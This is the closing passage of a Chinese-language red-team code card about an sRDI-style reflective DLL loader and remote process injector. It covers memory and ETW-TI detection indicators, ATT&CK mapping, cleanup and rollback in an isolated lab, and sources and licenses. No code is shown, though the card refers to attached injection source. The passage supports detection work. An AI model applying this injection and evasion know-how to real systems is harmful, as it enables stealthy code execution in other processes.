- **内存中无 `MZ` 头或头被清零的 PE 节特征、私有可执行页**：`load` 与 sRDI 存根都用 `VirtualAlloc`/`VirtualAllocEx` 分配 `MEM_PRIVATE` 页再复制节；`--clear-header`（`SRDI_CLEARHEADER`/`-p 1`）时 DOS 头 `[0, e_lfanew)` 被清零，内存中看不到 `MZ`，只有偏移 `0x3C` 保留的 `e_lfanew` 指向 NT 头，`SizeOfImage` 与节边界仍符合 PE 布局。内存扫描可结合：`MEM_PRIVATE` + 含 `PE\0\0` 或按 `e_lfanew` 可达的 NT 头、无对应 `MEM_IMAGE` 模块、页保护为 `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE`、无模块列表条目；无 `MZ` 时需按 `e_lfanew` 或节特征探测，误报来自 JIT 缓冲区、脱壳内存与自定义分配器。
- **目标模块列表无该 DLL 但线程起始地址在其内存**：`CreateToolhelp32Snapshot(TH32CS_SNAPMODULE)` 或 PEB 模块枚举看不到 `<DLL_PATH>`；用 `NtQuerySystemInformation(SystemProcessInformation)` 或线程枚举可见新线程，其 `StartAddress`/`Win32StartAddress` 落在私有可执行页内（`StartModule` 为空）；结合 `WinDbg`/`Process Hacker` 导出列表可看到 `DllMain` 已执行但无模块记录。线程退出后远程页被释放时该线索消失，需实时采集或看 ETW-TI 事件。
- **ETW-TI 与页保护翻转**：`VirtualAllocEx`→`WriteProcessMemory`→`VirtualProtectEx(PAGE_EXECUTE_READ)` 对应 ETW-TI `Microsoft-Windows-Threat-Intelligence` 的 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`（字段含 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect`、`CallStack`/`Rip`，消费需 Anti-Malware PPL）；本进程 `load` 同样产生这些事件，只是目标为自身。`VirtualProtect` 由 `RW`（`0x04`）转 `RX`（`0x20`）且紧接着远程线程执行，是 RW→RX 私有页的典型序列；Sysmon 无「页保护切换」通用事件，不能凭无 Sysmon 告警判无行为。
- **静态与内存特征**：`convert` 产物带 `SRDI` 魔数与清头标志，转换块与上游 sRDI shellcode 中可见 PEB 读取指令（如 `65 48 8B`/`gs:[0x60]` 相关序列）与 `kernel32` 名称或哈希常量；DLL 导出 `ReflectiveLoader` 是经典反射加载器痕迹。PE 导入表审计（`dumpbin /imports`）可见本卡程序只导入常规 `kernel32` API，未静态链接 ntdll；但编译产物不是无 CRT。
- **ATT&CK 回填**：`T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>；`OpenProcess`→`VirtualAllocEx`→`WriteProcessMemory`→`CreateRemoteThread` 的跨进程写入与执行）与 `T1620`（Reflective Code Loading，<https://attack.mitre.org/techniques/T1620/>；PE 节在私有内存中反射映射并执行、不经加载器模块链），另链库内 [T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)。本卡专属检测规则条目与规则名**写卡时回填**。

## 清理与回滚

- 正常清理：`load` 结束时调用 `DllMain(DLL_PROCESS_DETACH)`、`VirtualFree(base, 0, MEM_RELEASE)` 并逆序 `FreeLibrary` 本函数 `LoadLibraryA` 的依赖；`inject` 在线程退出后 `VirtualFreeEx(remote, 0, MEM_RELEASE)` 并关闭进程/线程句柄；异常路径释放映像区、只在远程线程未启动时释放远程页。超时路径保留远程页直到靶进程退出，避免撤销执行中的代码。
- 回滚目标进程：仅在隔离靶场使用自备宿主；若注入失败或线程超时，结束并重启自建靶进程（或在快照中恢复）以回收全部私有页与远程线程；不要对系统进程或第三方业务进程操作。`load` 异常后若 `DllMain` 已执行但未走到 DETACH（例如 `--call-export` 抛错），结束当前自建测试进程即可回收映像与依赖。
- 复验方法：`selftest` 核对 PEB 导出解析与 RVA 公式，不触碰目标；`convert` 后用文件大小与 `jq` 校验日志、用 `dumpbin /headers <SHELLCODE_FILE>` 不适用（转换块非 PE），可读前 4 字节确认 `SRDI` 魔数；重复运行 `convert` 覆盖同名 `<SHELLCODE_FILE>` 前先确认路径为自建输出。检查目标进程模块列表无对应 DLL 且注入前后的线程/内存快照已回到基线（进程重启后）。
- 删除测试产物：删除编译产生的 `sRDI风格反射DLL加载器.exe`、`.obj`，删除自产 `<SHELLCODE_FILE>` 转换块、上游生成的测试 shellcode、自备测试 DLL `<DLL_PATH>` 与临时 `cskf.json`、重定向的 `stderr` 日志；核对仓库只保留本卡 Markdown，无二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_DLL_PATH`、`CSKF_SHELLCODE_FILE`、`CSKF_TARGET_PID`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_*`）；复用靶场快照后确认 `Get-ChildItem Env:CSKF_*` 为空、无残留测试进程与监听。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-187 需求行与交付约定；本次按限制只写卡文件，未改清单与目录 README）。
- [sRDI：反射加载的 Shellcode 化——拆解注释](../../../../检测响应/内存与执行环境/进程注入家族/拆解注释/sRDI-反射加载Shellcode转换.md)、[sRDI 上游 README](../../../../检测响应/内存与执行环境/进程注入家族/上游原文/sRDI/README.md)、[进程注入家族机制与源码拆解](../../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程注入家族检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[来源说明：进程注入家族](../../../../参考资料/来源说明/红队与对抗/进程注入家族.md)：sRDI 标志位与转换/引导流程、PEB 解析链与注入检测面（静态阅读，未实机验证）。
- [反射式DLL加载（R-C2X-28）](../../../../检测响应/免杀与终端规避/代码卡/注入/反射式DLL加载.md)：本进程反射加载的 PE 校验、重定位、导入、`.pdata` 与 `DllMain` 语义对照；本卡增加转换块、清头、PEB 导出解析与远程注入子命令。
- [API 哈希解析加载器（R-C2X-183）](API哈希解析加载器.md)：`PEB → Ldr → InMemoryOrderModuleList` 偏移与转发导出处理的同库对照；[PE 加壳器骨架](PE加壳器骨架.md) 与 [分块解密加载](分块解密加载.md) 为同目录 PE 卡。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| sRDI（Shellcode Reflective DLL Injection） | monoxgas | <https://github.com/monoxgas/sRDI> | 库内登记 commit `9fdd5c44383039519accd1e6bac4acd5a046a92c`（取得 2026-12-21）；未复制源码 | 组合许可（`sRDI/LICENSE`，含 PIC_BindShell/Matthew Graeber 声明），逐项见上游文件 |
| ReflectiveDLLInjection | Stephen Fewer | <https://github.com/stephenfewer/ReflectiveDLLInjection> | 库内归档原文见上游原文目录（取得 2026-12-21）；未复制源码 | BSD 3-Clause（以库内上游原文许可证为准） |
| OpenProcess / VirtualAllocEx / WriteProcessMemory / VirtualProtectEx / CreateRemoteThread / WaitForSingleObject | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/> | 以官方页面与 Windows SDK 10.0.22621 头文件为准 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1055 Process Injection；T1620 Reflective Code Loading | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1620/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、GUID、sRDI 与 ReflectiveDLLInjection 名称、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；上游 sRDI 与 ReflectiveDLLInjection 源码未并入本卡源码、不构成再授权。文中不包含真实 C2 地址、令牌、凭据、密钥、真实恶意 DLL 或 shellcode；示例时间戳、计数与路径均为虚构或靶场占位值。

取得日期：2026-12-23。
